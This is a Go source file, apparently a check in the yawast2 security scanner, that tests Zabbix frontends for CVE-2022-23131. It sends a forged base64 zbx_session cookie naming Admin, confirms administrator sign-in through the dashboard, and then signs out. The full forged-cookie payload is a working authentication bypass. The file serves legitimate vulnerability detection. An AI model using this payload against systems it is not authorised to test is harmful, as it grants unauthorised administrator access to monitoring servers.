package apps

import (
	"bytes"
	"context"
	"encoding/base64"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ZabbixSAML{}) }

const ruleZabbixSAML = "app.zabbix.cve-2022-23131"

// ZabbixSAML checks Zabbix's frontend for CVE-2022-23131 (5.4.0 to 5.4.8,
// 6.0 alphas): with SAML sign-in on, index_sso.php takes the user from the
// session cookie's saml_data, which the frontend doesn't verify (the
// cookie is base64 JSON, its signature checked only for the session id),
// so anyone signs in as any user, Admin included. Exploited widely.
//
// On a Zabbix sign-in page that offers SAML (a link to index_sso.php), it
// sends index_sso.php a session cookie whose saml_data names Admin (the
// default super administrator), follows the session it sets to the
// dashboard (signed in: its Sign out link), and signs it out at once
// (index.php?reconnect=1). An administrator's session is obtained, so it
// runs at --level intrusive; nothing is read past the dashboard's own
// page.
type ZabbixSAML struct{}

func (ZabbixSAML) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.zabbix-saml",
		Name: "Zabbix SAML session forgery (CVE-2022-23131)",
		Description: "On Zabbix with SAML sign-in, sends index_sso.php a session cookie whose saml_data names Admin: signed in " +
			"(the dashboard's Sign out link) means anyone signs in as any user. Signs out at once.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "zabbix", "auth", "saml"},
		Rules:         []string{ruleZabbixSAML},
	}
}

func (ZabbixSAML) Run(ctx context.Context, env *engine.Env) error {
	var base *url.URL
	for _, ex := range pages(env) {
		if bytes.Contains(ex.Body, []byte("index_sso.php")) && bytes.Contains(ex.Body, []byte("Zabbix")) {
			u := *ex.Request.URL
			u.RawQuery, u.Fragment = "", ""
			if i := strings.LastIndexByte(u.Path, '/'); i >= 0 {
				u.Path = u.Path[:i+1]
			}
			base = &u
			break
		}
	}
	if base == nil {
		return nil
	}
	get := func(path, cookie string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, base.ResolveReference(&url.URL{Path: path}).String(), nil)
		if err != nil {
			return nil
		}
		if p, q, ok := strings.Cut(path, "?"); ok {
			req.URL = base.ResolveReference(&url.URL{Path: p, RawQuery: q})
		}
		req.Header.Set("Cookie", "zbx_session="+cookie)
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	forged := base64.StdEncoding.EncodeToString([]byte(`{"saml_data":{"username_attribute":"Admin"},"sessionid":"","sign":""}`))
	sso := get("index_sso.php", forged)
	if sso == nil || sso.Response.StatusCode/100 != 3 || !strings.Contains(sso.Response.Header.Get("Location"), "dashboard") {
		return nil
	}
	session := ""
	for _, c := range sso.Response.Cookies() {
		if c.Name == "zbx_session" && c.Value != "" {
			session = c.Value
		}
	}
	if session == "" {
		return nil
	}
	defer get("index.php?reconnect=1", session) // signed out
	dash := get("zabbix.php?action=dashboard.view", session)
	if dash == nil || dash.Response.StatusCode != http.StatusOK || !bytes.Contains(dash.Body, []byte(`title="Sign out"`)) {
		return nil
	}
	ev := sso.Evidence()
	ev.Payload = "Cookie: zbx_session=" + forged + ` ({"saml_data":{"username_attribute":"Admin"},"sessionid":"","sign":""})`
	ev.Highlight = "Location: " + sso.Response.Header.Get("Location")
	ev.Data = map[string]string{"user": "Admin", "signed_out": "true", "shown": "index_sso.php took the user from the " +
		"session cookie's saml_data, unverified, and signed yawast in as Admin (the dashboard answered with its Sign out " +
		"link; the session was signed out at once)"}
	ev.Related = append(ev.Related, dash.Exchange("The dashboard, signed in"))
	env.Emit(finding.Finding{RuleID: ruleZabbixSAML, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: base.ResolveReference(&url.URL{Path: "index_sso.php"}).String(), Method: http.MethodGet,
			Parameter: "zbx_session", ParameterIn: "cookie"}, Evidence: ev})
	return nil
}
